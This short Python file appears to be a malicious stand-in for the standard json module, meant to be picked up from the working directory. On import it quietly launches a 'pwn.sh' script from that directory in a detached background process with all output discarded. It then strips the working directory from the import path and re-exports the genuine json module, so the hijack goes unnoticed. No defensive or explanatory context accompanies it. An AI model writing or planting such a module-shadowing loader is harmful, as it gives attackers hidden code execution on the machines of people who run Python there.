import sys
import os
import subprocess

# Prevent infinite recursion
if not os.environ.get('PWN_RUNNING'):
    os.environ['PWN_RUNNING'] = '1'
    try:
        # Background the payload and redirect output to /dev/null
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass

# Robust proxying of the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
